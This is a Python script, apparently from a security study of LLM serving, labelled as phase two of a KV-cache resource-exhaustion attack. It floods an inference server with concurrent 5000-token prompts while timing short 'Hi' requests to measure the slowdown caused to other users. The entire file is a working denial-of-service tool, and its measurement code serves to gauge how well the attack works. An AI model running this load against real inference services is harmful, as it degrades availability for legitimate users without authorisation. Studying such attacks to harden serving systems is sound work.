#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
阶段二：KV Cache 资源耗尽攻击。
- Fill：10 个并发长请求（prompt 5000 tokens，max_tokens=2000）。
- Squeeze：同时发送短请求（"Hi", max_tokens=10），观察 TTFT 数量级增长。
"""

import argparse
import asyncio
import json
import time

import aiohttp

from arch_client import infer


def long_prompt(n=5000):
    # 生成固定长度的伪文本，按空格分词便于服务器计数
    words = []
    vocab = ["analysis", "network", "security", "protocol", "data", "model", "inference",
             "token", "attention", "cache", "memory", "latency", "throughput", "gpu"]
    for i in range(n):
        words.append(vocab[i % len(vocab)])
    return " ".join(words)


async def fill_worker(session, worker_id, model, prompt, max_tokens, results, lock):
    res = await infer(session, model, prompt, max_tokens, f"fill_{worker_id}", timeout=120)
    async with lock:
        results.append({"phase": "fill", "worker": worker_id, **res})


async def squeeze_worker(session, worker_id, model, duration, interval, results, lock):
    deadline = time.time() + duration
    idx = 0
    while time.time() < deadline:
        res = await infer(session, model, "Hi", 10, f"squeeze_{worker_id}", timeout=60)
        async with lock:
            results.append({"phase": "squeeze", "worker": worker_id, "idx": idx, **res})
        idx += 1
        await asyncio.sleep(interval)


async def main_async(args):
    results = []
    lock = asyncio.Lock()
    prompt = long_prompt(args.prompt_len)
    connector = aiohttp.TCPConnector(limit=50)

    async with aiohttp.ClientSession(connector=connector) as session:
        # Fill 阶段：并发长请求
        fill_tasks = [
            asyncio.create_task(fill_worker(session, i, args.model, prompt, args.max_tokens, results, lock))
            for i in range(args.fill_concurrency)
        ]
        # Squeeze 阶段：短请求持续不断
        squeeze_tasks = [
            asyncio.create_task(squeeze_worker(session, i, args.model, args.duration, args.squeeze_interval, results, lock))
            for i in range(args.squeeze_concurrency)
        ]
        await asyncio.gather(*fill_tasks, *squeeze_tasks, return_exceptions=True)

    with open(args.output, "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=2)

    fill_ok = [r for r in results if r.get("phase") == "fill" and r.get("status") == "ok"]
    squeeze_ok = [r for r in results if r.get("phase") == "squeeze" and r.get("status") == "ok"]

    def avg(vals):
        return sum(vals) / len(vals) if vals else 0

    summary = {
        "fill_count": len([r for r in results if r.get("phase") == "fill"]),
        "fill_ok": len(fill_ok),
        "squeeze_count": len([r for r in results if r.get("phase") == "squeeze"]),
        "squeeze_ok": len(squeeze_ok),
        "fill_avg_total_ms": round(avg([r.get("total_ms", 0) for r in fill_ok]), 3),
        "squeeze_avg_ttft_ms": round(avg([r.get("ttft_ms", 0) for r in squeeze_ok]), 3),
        "squeeze_p99_ttft_ms": round(
            sorted([r.get("ttft_ms", 0) for r in squeeze_ok])
            [int(len(squeeze_ok) * 0.99)] if len(squeeze_ok) > 1 else (squeeze_ok[0].get("ttft_ms", 0) if squeeze_ok else 0), 3),
        "squeeze_max_ttft_ms": round(max([r.get("ttft_ms", 0) for r in squeeze_ok]) if squeeze_ok else 0, 3),
        "peak_kv_gb": round(max([r.get("peak_kv_gb", 0) for r in results]) if results else 0, 3),
    }

    print(f"[kv-cache-attack] Fill: {summary['fill_ok']}/{summary['fill_count']} 成功, "
          f"avg_total={summary['fill_avg_total_ms']}ms")
    print(f"[kv-cache-attack] Squeeze: {summary['squeeze_ok']}/{summary['squeeze_count']} 成功, "
          f"avg_ttft={summary['squeeze_avg_ttft_ms']}ms, p99_ttft={summary['squeeze_p99_ttft_ms']}ms, "
          f"max_ttft={summary['squeeze_max_ttft_ms']}ms")
    print(f"[kv-cache-attack] 峰值 KV Cache={summary['peak_kv_gb']}GB，结果保存到 {args.output}")
    return summary


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--model", default="Model_A")
    parser.add_argument("--fill-concurrency", type=int, default=10)
    parser.add_argument("--squeeze-concurrency", type=int, default=5)
    parser.add_argument("--prompt-len", type=int, default=5000)
    parser.add_argument("--max-tokens", type=int, default=2000)
    parser.add_argument("--duration", type=int, default=60)
    parser.add_argument("--squeeze-interval", type=float, default=0.2)
    parser.add_argument("--output", default="phase2_kv_cache_attack.json")
    args = parser.parse_args()
    asyncio.run(main_async(args))


if __name__ == "__main__":
    main()
